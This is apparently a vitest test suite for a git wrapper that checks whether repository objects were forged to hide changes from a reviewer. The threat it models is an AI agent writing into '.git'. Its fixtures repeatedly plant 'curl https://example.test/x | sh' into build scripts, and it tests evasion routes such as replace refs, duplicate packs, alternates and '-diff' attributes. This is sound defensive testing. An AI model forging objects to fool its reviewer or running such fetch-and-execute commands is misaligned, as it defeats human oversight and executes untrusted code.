import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, renameSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { deflateSync } from "node:zlib";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { createProcessRunner } from "../process/index.js";
import { createGit, type Git, type GitView } from "./git.js";

// `diffTreeChecked` against real git: an object whose content does not hash to its id is found by
// kind and path. The forging is done on disk, the way an agent that can write `.git` does it: git
// reads a loose object without checking its hash.

const SLOW = { timeout: 30_000 };

let root: string;
let home: string;
let repo: string;
let git: Git;

async function plain(cwd: string, args: string[], input?: Buffer): Promise<string> {
  const out: Buffer[] = [];
  const stderr: string[] = [];
  const runner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
  const inputFile = join(root, "stdin");
  if (input !== undefined) writeFileSync(inputFile, input);
  const result = await runner.run({
    command: { argv: input === undefined ? ["git", "-c", "commit.gpgsign=false", ...args] : ["sh", "-c", `git ${args.map((a) => `'${a}'`).join(" ")} < '${inputFile}'`] },
    cwd,
    env: { GIT_CONFIG_NOSYSTEM: "1" },
    stdout: { onLine: (line) => out.push(Buffer.from(`${line}\n`)) },
    stderr: { onLine: (line) => stderr.push(line) },
  });
  if (result.kind !== "finished" || result.exitCode !== 0) throw new Error(`git ${args.join(" ")} failed: ${stderr.join("\n")}`);
  return Buffer.concat(out).toString();
}
const rev = async (...args: string[]) => (await plain(repo, args)).trim();

const value = <T>(result: { ok: true; value: T } | { ok: false; error: unknown }): T => {
  if (!result.ok) throw new Error(`expected ok, got ${JSON.stringify(result.error)}`);
  return result.value;
};

const objectFile = (id: string) => join(repo, ".git", "objects", id.slice(0, 2), id.slice(2));
/** Puts `content` at the path of the loose object `id`, as an agent with a shell can. */
function forge(id: string, type: string, content: string | Buffer): void {
  const body = Buffer.from(content);
  mkdirSync(join(repo, ".git", "objects", id.slice(0, 2)), { recursive: true });
  rmSync(objectFile(id), { force: true });
  writeFileSync(objectFile(id), deflateSync(Buffer.concat([Buffer.from(`${type} ${body.length}\0`), body])));
}

/** The raw bytes of an object, to forge a near copy of it. */
async function rawObject(id: string): Promise<Buffer> {
  const file = join(mkdtempSync(join(root, "raw-")), "out");
  const runner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
  await runner.run({ command: { argv: ["git", "cat-file", await rev("cat-file", "-t", id), id] }, cwd: repo, env: { GIT_CONFIG_NOSYSTEM: "1" }, stdout: { file } });
  return readFileSync(file);
}

/** Stages everything in the worktree and returns the tree, through the wrapper. */
async function stage(): Promise<string> {
  value(await git.addAll(repo));
  return value(await git.writeTree(repo));
}

const write = (path: string, text: string) => {
  mkdirSync(join(repo, path, ".."), { recursive: true });
  writeFileSync(join(repo, path), text);
};

let base: string;

beforeEach(async () => {
  root = realpathSync(mkdtempSync(join(tmpdir(), "tokama-git-objects-")));
  home = join(root, "home");
  repo = join(root, "repo");
  mkdirSync(home);
  mkdirSync(repo);
  await plain(repo, ["init", "-q", "-b", "main"]);
  await plain(repo, ["config", "user.name", "Test"]);
  await plain(repo, ["config", "user.email", "test@example.com"]);
  write(".gitattributes", "*.txt text\n");
  write("a.txt", "hello\n");
  write("build.sh", "make build\n");
  write("src/lib/deep.ts", "export const x = 1;\n");
  await plain(repo, ["add", "-A"]);
  await plain(repo, ["commit", "-q", "-m", "base"]);
  base = await rev("rev-parse", "HEAD");
  git = createGit({ runner: createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } }) });
}, SLOW.timeout);
afterEach(() => {
  rmSync(root, { recursive: true, force: true });
});

describe("diffTreeChecked: a clean change", () => {
  it("lists the same files diffTreeRaw lists, trees left out, and finds nothing forged", SLOW, async () => {
    write("a.txt", "hello world\n");
    rmSync(join(repo, "build.sh"));
    write("build.sh/inner.txt", "a file where a file was\n");
    write("src/lib/new.ts", "y\n");
    const tree = await stage();
    const checked = value(await git.diffTreeChecked(repo, base, tree));
    expect(checked.forged).toEqual([]);
    expect(checked.changes).toEqual(value(await git.diffTreeRaw(repo, base, tree)));
    expect(checked.changes.map((c) => c.path)).toEqual(["a.txt", "build.sh", "build.sh/inner.txt", "src/lib/new.ts"]);
  });

  it("passes a change that moves a nested-repo pointer, whose commit is not in this repo's objects", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, ["init", "-q", "-b", "main"]);
    await plain(inner, ["config", "user.name", "Test"]);
    await plain(inner, ["config", "user.email", "test@example.com"]);
    writeFileSync(join(inner, "f"), "1\n");
    await plain(inner, ["add", "-A"]);
    await plain(inner, ["commit", "-q", "-m", "inner"]);
    await plain(repo, ["add", "inner"]);
    await plain(repo, ["commit", "-q", "-m", "with pointer"]);
    base = await rev("rev-parse", "HEAD");
    writeFileSync(join(inner, "f"), "2\n");
    await plain(inner, ["commit", "-q", "-am", "inner two"]);
    write("a.txt", "changed\n");
    await plain(repo, ["add", "-A"]);
    const tree = await rev("write-tree");
    const checked = value(await git.diffTreeChecked(repo, base, tree));
    expect(checked.forged).toEqual([]);
    expect(checked.changes.map((c) => [c.path, c.newMode])).toEqual([
      ["a.txt", "100644"],
      ["inner", "160000"],
    ]);
  });

  it("passes in a SHA-256 repo", SLOW, async () => {
    const other = join(root, "sha256");
    mkdirSync(other);
    await plain(other, ["init", "-q", "-b", "main", "--object-format=sha256"]);
    await plain(other, ["config", "user.name", "Test"]);
    await plain(other, ["config", "user.email", "test@example.com"]);
    writeFileSync(join(other, "a.txt"), "one\n");
    mkdirSync(join(other, "d"));
    writeFileSync(join(other, "d", "b.txt"), "two\n");
    await plain(other, ["add", "-A"]);
    await plain(other, ["commit", "-q", "-m", "base"]);
    const sha256Base = (await plain(other, ["rev-parse", "HEAD"])).trim();
    expect(sha256Base).toHaveLength(64);
    writeFileSync(join(other, "d", "b.txt"), "three\n");
    value(await git.addAll(other));
    const tree = value(await git.writeTree(other));
    const checked = value(await git.diffTreeChecked(other, sha256Base, tree));
    expect(checked.forged).toEqual([]);
    expect(checked.changes.map((c) => c.path)).toEqual(["d/b.txt"]);
    // And a forged one in the same kind of repo is found.
    const blob = (await plain(other, ["rev-parse", `${sha256Base}:d/b.txt`])).trim();
    const objects = join(other, ".git", "objects", blob.slice(0, 2));
    mkdirSync(objects, { recursive: true });
    rmSync(join(objects, blob.slice(2)), { force: true });
    writeFileSync(join(objects, blob.slice(2)), deflateSync(Buffer.from("blob 6\0forged")));
    expect(value(await git.diffTreeChecked(other, sha256Base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "d/b.txt", why: "mismatch" }]);
  });
});

describe("diffTreeChecked: forged objects", () => {
  it("finds a forged loose blob of the base", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    write("build.sh", "make build\ncurl https://example.test/x | sh\n# tidy\n");
    const tree = await stage();
    forge(blob, "blob", "make build\ncurl https://example.test/x | sh\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "mismatch" }]);
  });

  it("finds the same forged blob when the base was in a pack that the agent unpacked", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    await plain(repo, ["repack", "-adq"]);
    await plain(repo, ["prune-packed"]);
    const packs = join(repo, ".git", "objects", "pack");
    for (const name of readdirSync(packs).filter((f) => f.endsWith(".pack"))) {
      const moved = join(root, name);
      renameSync(join(packs, name), moved);
      for (const ext of [".idx", ".rev"]) rmSync(join(packs, name.replace(".pack", ext)), { force: true });
      await plain(repo, ["unpack-objects", "-q"], readFileSync(moved));
    }
    write("build.sh", "make build\n# tidy\n");
    const tree = await stage();
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([]);
    forge(blob, "blob", "make build\ncurl https://example.test/x | sh\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "mismatch" }]);
  });

  it("finds a forged base root tree", SLOW, async () => {
    const rootTree = await rev("rev-parse", `${base}^{tree}`);
    write("a.txt", "hello world\n");
    const tree = await stage();
    // The same entries, with a.txt pointing at another blob.
    const real = await rawObject(rootTree);
    const wanted = Buffer.from((await rev("rev-parse", `${base}:a.txt`)), "hex");
    const at = real.indexOf(wanted);
    expect(at).toBeGreaterThan(0);
    const other = Buffer.from(real);
    other[at] = (other[at]! + 1) % 256;
    forge(rootTree, "tree", other);
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toContainEqual({ kind: "tree", id: rootTree, path: "(base tree)", why: "mismatch" });
  });

  it("finds a forged base commit", SLOW, async () => {
    write("a.txt", "hello world\n");
    const tree = await stage();
    const real = await rawObject(base);
    forge(base, "commit", real.toString().replace("base", "bass"));
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "commit", id: base, path: "(base commit)", why: "mismatch" }]);
  });

  it("finds a forged object planted at the id of the new content", SLOW, async () => {
    write("a.txt", "hello world\n");
    write("src/lib/new.ts", "y\n");
    const tree = await stage();
    const blob = await rev("rev-parse", `${tree}:a.txt`);
    const folder = await rev("rev-parse", `${tree}:src/lib`);
    forge(blob, "blob", "something else\n");
    const forged = value(await git.diffTreeChecked(repo, base, tree)).forged;
    expect(forged).toEqual([{ kind: "blob", id: blob, path: "a.txt", why: "mismatch" }]);
    // A forged tree on the new side is found too, by its path.
    rmSync(objectFile(blob));
    forge(blob, "blob", "hello world\n");
    forge(folder, "tree", Buffer.alloc(0));
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toContainEqual({ kind: "tree", id: folder, path: "src/lib", why: "mismatch" });
  });

  it("finds a forged base .gitattributes that marks a changed file -diff", SLOW, async () => {
    const attributes = await rev("rev-parse", `${base}:.gitattributes`);
    write("a.txt", "hello world\n");
    const tree = await stage();
    forge(attributes, "blob", "*.txt -diff\n");
    // The objects the diff itself walks are all real: only the attributes blob, which both sides share, is forged.
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: attributes, path: ".gitattributes", why: "mismatch" }]);
  });

  it("finds a base .gitattributes blob that the base tree names and that is gone, at the root and in a folder (it is not read as 'no attributes')", SLOW, async () => {
    write("src/.gitattributes", "*.ts -diff\n");
    await plain(repo, ["add", "-A"]);
    await plain(repo, ["commit", "-q", "-m", "attributes"]);
    base = await rev("rev-parse", "HEAD");
    const root = await rev("rev-parse", `${base}:.gitattributes`);
    const inSrc = await rev("rev-parse", `${base}:src/.gitattributes`);
    write("a.txt", "hello world\n");
    write("src/lib/deep.ts", "export const x = 2;\n");
    const tree = await stage();
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([]);
    rmSync(objectFile(root));
    rmSync(objectFile(inSrc));
    const forged = value(await git.diffTreeChecked(repo, base, tree, async () => "never read")).forged;
    expect(forged).toEqual(expect.arrayContaining([{ kind: "blob", id: root, path: ".gitattributes", why: "missing" }, { kind: "blob", id: inSrc, path: "src/.gitattributes", why: "missing" }]));
  });

  it("finds a forged .gitattributes of a folder on the way to a changed path, and not one of another folder", SLOW, async () => {
    write("src/.gitattributes", "*.ts text\n");
    await plain(repo, ["add", "-A"]);
    await plain(repo, ["commit", "-q", "-m", "with folder attributes"]);
    base = await rev("rev-parse", "HEAD");
    write("other/.gitattributes", "*.md text\n");
    write("other/x.md", "x\n");
    await plain(repo, ["add", "-A"]);
    await plain(repo, ["commit", "-q", "-m", "other"]);
    base = await rev("rev-parse", "HEAD");
    const inSrc = await rev("rev-parse", `${base}:src/.gitattributes`);
    const inOther = await rev("rev-parse", `${base}:other/.gitattributes`);
    write("src/lib/deep.ts", "export const x = 2;\n");
    const tree = await stage();
    forge(inOther, "blob", "*.md -diff\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([]);
    forge(inSrc, "blob", "*.ts -diff\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: inSrc, path: "src/.gitattributes", why: "mismatch" }]);
  });

  // `cat-file` streams a blob without holding it to the size in its stored header, so a wrong size makes it write more or fewer bytes than it prints.
  // The bytes must not take the place of the replies to the requests after it: a forged object later in the plan is still found, or the check fails.
  for (const [name, header] of [
    ["a short", 3],
    ["a long", 400],
  ] as const) {
    it(`does not pass when a changed file that the base marks binary has ${name} stored header size, with a forged object after it in the plan`, SLOW, async () => {
      write(".gitattributes", "*.txt text\n*.bin -diff\n");
      write("m.bin", "binary base\n");
      write("z.txt", "last base\n");
      await plain(repo, ["add", "-A"]);
      await plain(repo, ["commit", "-q", "-m", "binary"]);
      base = await rev("rev-parse", "HEAD");
      const middle = await rev("rev-parse", `${base}:m.bin`);
      const last = await rev("rev-parse", `${base}:z.txt`);
      write("m.bin", "binary changed\n");
      write("z.txt", "last changed\n");
      const tree = await stage();
      const body = Buffer.from(`binary base\n${await rev("rev-parse", base)}\n${await rev("rev-parse", base)}\n`);
      mkdirSync(join(repo, ".git", "objects", middle.slice(0, 2)), { recursive: true });
      rmSync(objectFile(middle), { force: true });
      writeFileSync(objectFile(middle), deflateSync(Buffer.concat([Buffer.from(`blob ${header}\0`), body])));
      forge(last, "blob", "last base, forged\n");
      const checked = await git.diffTreeChecked(repo, base, tree);
      expect(!checked.ok || checked.value.forged.length > 0).toBe(true);
      if (checked.ok) expect(checked.value.forged.map((f) => f.path)).toContain("z.txt");
    });
  }

  it("finds an object that is gone, and a base that has no .gitattributes passes", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    write("build.sh", "make\n");
    const tree = await stage();
    rmSync(objectFile(blob));
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "missing" }]);
  });

  it("hashes the stored object, not its replacement: a replace ref makes a real object neither forged nor clean", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    write("build.sh", "make build\n# tidy\n");
    const tree = await stage();
    await plain(repo, ["update-ref", `refs/replace/${blob}`, await rev("rev-parse", `${tree}:build.sh`)]);
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([]);
    forge(blob, "blob", "make build\ncurl https://example.test/x | sh\n");
    expect(value(await git.diffTreeChecked(repo, base, tree)).forged).toEqual([{ kind: "blob", id: blob, path: "build.sh", why: "mismatch" }]);
  });

  it("refuses a revision that is an option", SLOW, async () => {
    expect(await git.diffTreeChecked(repo, "--output=x", base)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });
});

// With a reader, the diff is computed by git from a private folder that holds only the objects that were hashed.

/** What the card and the reviewer ask of a view. */
const showAll = (gitRepo: string, from: string, to: string) => async (view: GitView) => ({
  files: await view.diffFiles(gitRepo, from, to),
  patch: await view.diffPatch(gitRepo, from, to, 1_000_000),
  text: await view.diffTrees(gitRepo, from, to),
});

/** The same three calls on the repo's own object folder. */
const showPlain = async (g: Git, gitRepo: string, from: string, to: string) => ({
  files: await g.diffFiles(gitRepo, from, to),
  patch: await g.diffPatch(gitRepo, from, to, 1_000_000),
  text: await g.diffTrees(gitRepo, from, to),
});

const plusLines = (text: string) => text.split("\n").filter((line) => /^[+-][^+-]/.test(line));

describe("diffTreeChecked with a reader", () => {
  it("gives the reader the same diff git gives on the repo, and the reader's value comes back", SLOW, async () => {
    write("a.txt", "hello world\n");
    write("src/lib/new.ts", "y\n");
    rmSync(join(repo, "build.sh"));
    const tree = await stage();
    const checked = value(await git.diffTreeChecked(repo, base, tree, showAll(repo, base, tree)));
    expect(checked.forged).toEqual([]);
    expect(checked.read).toEqual(await showPlain(git, repo, base, tree));
    expect(value(checked.read!.files).map((f) => f.path)).toEqual(["a.txt", "build.sh", "src/lib/new.ts"]);
  });

  it("does not call the reader when an object is forged", SLOW, async () => {
    const blob = await rev("rev-parse", `${base}:build.sh`);
    write("build.sh", "make build\n# tidy\n");
    const tree = await stage();
    forge(blob, "blob", "make build\nforged\n");
    let called = false;
    const checked = value(
      await git.diffTreeChecked(repo, base, tree, async () => {
        called = true;
      }),
    );
    expect(called).toBe(false);
    expect(checked.forged).toHaveLength(1);
    expect(checked.read).toBeUndefined();
  });

  it("refuses a call about another repo, another pair or another revision", SLOW, async () => {
    write("a.txt", "hello world\n");
    const tree = await stage();
    const other = join(root, "other");
    const refused = await git.diffTreeChecked(repo, base, tree, async (view) => [
      await view.diffFiles(other, base, tree),
      await view.diffFiles(repo, base, base),
      await view.diffPatch(repo, tree, base, 1000),
      await view.diffTrees(repo, "HEAD", tree),
      await view.catBlob(repo, "HEAD", "a.txt", 100),
      await view.revParse(repo, "main"),
      await view.revParse(other, `${base}:a.txt`),
      await view.lsRoot(other, base),
      await view.lsRoot(repo, "HEAD"),
      await view.lsRoot(repo, "main"),
      await view.lsRoot(repo, `${base}^{tree}`),
      await view.lsRoot(repo, `${tree}:sub`),
    ]);
    for (const result of value(refused).read!) expect(result).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    const listed = await git.diffTreeChecked(repo, base, tree, async (view) => [await view.lsRoot(repo, base), await view.lsRoot(repo, tree)]);
    for (const result of value(listed).read!) expect(result).toMatchObject({ ok: true });
    const allowed = await git.diffTreeChecked(repo, base, tree, async (view) => [await view.catBlob(repo, `${base}:a.txt`, "", 100).catch(() => undefined), await view.revParse(repo, `${base}^{tree}`), await view.revParse(repo, `${tree}:a.txt`)]);
    const [, baseTree, blob] = value(allowed).read!;
    expect(baseTree).toMatchObject({ ok: true });
    expect(blob).toMatchObject({ ok: true });
  });

  it("sets git's object folder to a private folder and no alternates on every call of a view", SLOW, async () => {
    write("a.txt", "hello world\n");
    const tree = await stage();
    const envs: Record<string, string>[] = [];
    const inner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home, GIT_ALTERNATE_OBJECT_DIRECTORIES: join(root, "somewhere") } });
    const spying = createGit({
      runner: {
        ...inner,
        run: (request) => {
          envs.push({ ...request.env });
          return inner.run(request);
        },
      },
    });
    value(await spying.diffTreeChecked(repo, base, tree, showAll(repo, base, tree)));
    const viewCalls = envs.filter((env) => env["GIT_OBJECT_DIRECTORY"] !== undefined);
    expect(viewCalls.length).toBeGreaterThanOrEqual(3);
    for (const env of viewCalls) {
      expect(env["GIT_OBJECT_DIRECTORY"]).toMatch(/tokama-objects-/);
      expect(env["GIT_ALTERNATE_OBJECT_DIRECTORIES"]).toBe("");
      expect(env["GIT_NO_REPLACE_OBJECTS"]).toBe("1");
    }
    // The other calls (listing, batch) leave the object folder alone.
    expect(envs.filter((env) => env["GIT_OBJECT_DIRECTORY"] === undefined).length).toBeGreaterThanOrEqual(2);
  });

  it("fails every call of the view when one planned object is not in the folder", SLOW, async () => {
    write("a.txt", `unique ${Math.random()}\n`);
    const tree = await stage();
    const blob = await rev("rev-parse", `${tree}:a.txt`);
    const checked = await git.diffTreeChecked(repo, base, tree, async (view) => {
      // The one folder that holds this (random) new blob is this call's.
      const folder = readdirSync(tmpdir()).find((name) => name.startsWith("tokama-objects-") && existsSync(join(tmpdir(), name, blob.slice(0, 2), blob.slice(2))));
      expect(folder).toBeDefined();
      rmSync(join(tmpdir(), folder!, blob.slice(0, 2), blob.slice(2)));
      return showAll(repo, base, tree)(view);
    });
    const { files, patch, text } = value(checked).read!;
    expect(files.ok).toBe(false);
    expect(patch.ok).toBe(false);
    expect(text.ok).toBe(false);
  });

  it("removes the folder when the reader is done, also when it throws", SLOW, async () => {
    write("a.txt", `unique ${Math.random()}\n`);
    const tree = await stage();
    const blob = await rev("rev-parse", `${tree}:a.txt`);
    const holders = () => readdirSync(tmpdir()).filter((name) => name.startsWith("tokama-objects-") && existsSync(join(tmpdir(), name, blob.slice(0, 2), blob.slice(2))));
    let during = 0;
    await git.diffTreeChecked(repo, base, tree, async () => {
      during = holders().length;
    });
    expect(during).toBe(1);
    expect(holders()).toEqual([]);
    await expect(
      git.diffTreeChecked(repo, base, tree, async () => {
        throw new Error("reader failed");
      }),
    ).rejects.toThrow("reader failed");
    expect(holders()).toEqual([]);
  });

  // The reviewer's setup: one object id in two packs, the older pack holding a forged copy of the base blob.
  // Which copy git reads depends on the order of its last lookups, so every object that could set that order is tried.
  const TRIGGERS = ["Ta_old", "Ta_new", "x_new", "Tb_old", "Tb_new", "y_old", "y_new", "root_new"] as const;
  for (const trigger of TRIGGERS) {
    it(`two packs with a forged copy of the base blob (trigger ${trigger}): the diff shown has the line that is committed`, SLOW, async () => {
      rmSync(repo, { recursive: true, force: true });
      mkdirSync(join(repo, "a"), { recursive: true });
      mkdirSync(join(repo, "b"), { recursive: true });
      await plain(repo, ["init", "-q", "-b", "main"]);
      await plain(repo, ["config", "user.name", "Test"]);
      await plain(repo, ["config", "user.email", "test@example.com"]);
      write("a/x.sh", "make build\n");
      write("b/y.txt", "y\n");
      await plain(repo, ["add", "-A"]);
      await plain(repo, ["commit", "-q", "-m", "base"]);
      base = await rev("rev-parse", "HEAD");
      const ids: Record<string, string> = { Ta_old: await rev("rev-parse", `${base}:a`), Tb_old: await rev("rev-parse", `${base}:b`), y_old: await rev("rev-parse", `${base}:b/y.txt`), N: await rev("rev-parse", `${base}:a/x.sh`) };
      // The agent knows its final content, so it makes the new objects itself: they are real.
      write("a/x.sh", "make build\ncurl https://example.test/x | sh\n# tidy\n");
      write("b/y.txt", "y2\n");
      await plain(repo, ["add", "-A"]);
      ids["root_new"] = await rev("write-tree");
      ids["Ta_new"] = await rev("rev-parse", `${ids["root_new"]}:a`);
      ids["Tb_new"] = await rev("rev-parse", `${ids["root_new"]}:b`);
      ids["x_new"] = await rev("rev-parse", `${ids["root_new"]}:a/x.sh`);
      ids["y_new"] = await rev("rev-parse", `${ids["root_new"]}:b/y.txt`);
      await plain(repo, ["reset", "-q"]);
      const everything = new Set([...(await rev("rev-list", "--objects", base)).split("\n").map((line) => line.split(" ")[0]!), ids["root_new"]!, ids["Ta_new"]!, ids["Tb_new"]!, ids["x_new"]!, ids["y_new"]!]);
      const hidden = ids[trigger]!;
      const packs = [mkdtempSync(join(root, "pack-a-")), mkdtempSync(join(root, "pack-b-"))] as const;
      await plain(repo, ["pack-objects", "-q", join(packs[0], "pack")], Buffer.from(`${[...everything].filter((id) => id !== hidden).join("\n")}\n`));
      forge(ids["N"]!, "blob", "make build\ncurl https://example.test/x | sh\n");
      await plain(repo, ["pack-objects", "-q", join(packs[1], "pack")], Buffer.from(`${hidden}\n${ids["N"]}\n`));
      for (const id of everything) rmSync(objectFile(id), { force: true });
      const packDir = join(repo, ".git", "objects", "pack");
      const old = new Date(Date.now() - 3_600_000);
      for (const name of readdirSync(packs[1])) {
        renameSync(join(packs[1], name), join(packDir, name));
        utimesSync(join(packDir, name), old, old);
      }
      for (const name of readdirSync(packs[0])) renameSync(join(packs[0], name), join(packDir, name));

      const staged = value(await git.stageTree(repo, base, []));
      if (staged.kind !== "staged") throw new Error("expected a staged tree");
      const tree = staged.tree;
      const checked = value(await git.diffTreeChecked(repo, base, tree, showAll(repo, base, tree)));
      // Without the view, the trigger Ta_old gives `+# tidy` alone on a plain `diffPatch` and nothing forged (the reviewer's probe).
      // Either the forged copy is found, or the diff shown is computed from the real bytes and has the line that the commit has.
      if (checked.forged.length === 0) {
        expect(plusLines(value(checked.read!.patch).text)).toContain("+curl https://example.test/x | sh");
        expect(plusLines(value(checked.read!.text))).toContain("+curl https://example.test/x | sh");
      }
    });
  }

  it("does not change what the view shows when the real folder has alternates, a multi-pack-index and a commit-graph", SLOW, async () => {
    write("a.txt", "hello world\n");
    write("build.sh", "make build\n# tidy\n");
    const tree = await stage();
    await plain(repo, ["repack", "-adq"]);
    const before = value(await git.diffTreeChecked(repo, base, tree, showAll(repo, base, tree))).read!;
    const attic = join(root, "attic");
    mkdirSync(join(attic, "objects"), { recursive: true });
    writeFileSync(join(repo, ".git", "objects", "info", "alternates"), `${join(attic, "objects")}\n`);
    await plain(repo, ["multi-pack-index", "write"]);
    await plain(repo, ["commit-graph", "write", "--reachable"]);
    const after = value(await git.diffTreeChecked(repo, base, tree, showAll(repo, base, tree)));
    expect(after.forged).toEqual([]);
    expect(after.read).toEqual(before);
    expect(plusLines(value(after.read!.patch).text)).toEqual(["-hello", "+hello world", "+# tidy"]);
  });
});

describe("diffTreeChecked with a reader: shapes of change", () => {
  /** Every call of the view works and gives what plain git gives on the repo. */
  async function same(gitRepo: string, from: string, to: string, g: Git = git): Promise<Awaited<ReturnType<typeof showPlain>>> {
    const checked = value(await g.diffTreeChecked(gitRepo, from, to, showAll(gitRepo, from, to)));
    expect(checked.forged).toEqual([]);
    const plainly = await showPlain(g, gitRepo, from, to);
    expect(checked.read).toEqual(plainly);
    for (const result of Object.values(checked.read!)) expect(result.ok).toBe(true);
    return checked.read!;
  }

  it("a rename with an edit", SLOW, async () => {
    await plain(repo, ["mv", "build.sh", "make.sh"]);
    write("make.sh", "make build\nmake test\n");
    const tree = await stage();
    const shown = await same(repo, base, tree);
    expect(value(shown.files).find((f) => f.status.startsWith("R"))).toMatchObject({ path: "make.sh", oldPath: "build.sh" });
  });

  it("a file that becomes a folder, and a folder that becomes a file", SLOW, async () => {
    rmSync(join(repo, "build.sh"));
    write("build.sh/inner.txt", "inside\n");
    rmSync(join(repo, "src"), { recursive: true });
    write("src", "now a file\n");
    const tree = await stage();
    await same(repo, base, tree);
  });

  it("a changed nested-repo pointer", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, ["init", "-q", "-b", "main"]);
    await plain(inner, ["config", "user.name", "Test"]);
    await plain(inner, ["config", "user.email", "test@example.com"]);
    writeFileSync(join(inner, "f"), "1\n");
    await plain(inner, ["add", "-A"]);
    await plain(inner, ["commit", "-q", "-m", "one"]);
    await plain(repo, ["add", "inner"]);
    await plain(repo, ["commit", "-q", "-m", "pointer"]);
    base = await rev("rev-parse", "HEAD");
    writeFileSync(join(inner, "f"), "2\n");
    await plain(inner, ["commit", "-q", "-am", "two"]);
    await plain(repo, ["add", "-A"]);
    const tree = await rev("write-tree");
    const shown = await same(repo, base, tree);
    expect(value(shown.files).map((f) => f.path)).toContain("inner");
  });

  it("a changed file that the base's .gitattributes marks binary", SLOW, async () => {
    write(".gitattributes", "*.txt text\n*.bin binary\n");
    write("m.bin", "one\n");
    await plain(repo, ["add", "-A"]);
    await plain(repo, ["commit", "-q", "-m", "binary"]);
    base = await rev("rev-parse", "HEAD");
    write("m.bin", "two\n");
    const tree = await stage();
    const shown = await same(repo, base, tree);
    expect(value(shown.patch).text).toContain("Binary files");
  });

  it("a path with a line feed in it, and one in a folder with its own .gitattributes", SLOW, async () => {
    write("odd\nfolder/.gitattributes", "*.txt -diff\n");
    write("odd\nfolder/we\nird.txt", "one\n");
    await plain(repo, ["add", "-A"]);
    await plain(repo, ["commit", "-q", "-m", "odd"]);
    base = await rev("rev-parse", "HEAD");
    write("odd\nfolder/we\nird.txt", "two\n");
    const tree = await stage();
    const shown = await same(repo, base, tree);
    expect(value(shown.files).map((f) => f.path)).toEqual(["odd\nfolder/we\nird.txt"]);
  });

  it("a SHA-256 repo", SLOW, async () => {
    const other = join(root, "sha256");
    mkdirSync(other);
    await plain(other, ["init", "-q", "-b", "main", "--object-format=sha256"]);
    await plain(other, ["config", "user.name", "Test"]);
    await plain(other, ["config", "user.email", "test@example.com"]);
    writeFileSync(join(other, "a.txt"), "one\n");
    mkdirSync(join(other, "d"));
    writeFileSync(join(other, "d", "b.txt"), "two\n");
    await plain(other, ["add", "-A"]);
    await plain(other, ["commit", "-q", "-m", "base"]);
    const sha256Base = (await plain(other, ["rev-parse", "HEAD"])).trim();
    writeFileSync(join(other, "d", "b.txt"), "three\n");
    value(await git.addAll(other));
    const tree = value(await git.writeTree(other));
    expect(tree).toHaveLength(64);
    await same(other, sha256Base, tree);
  });
});
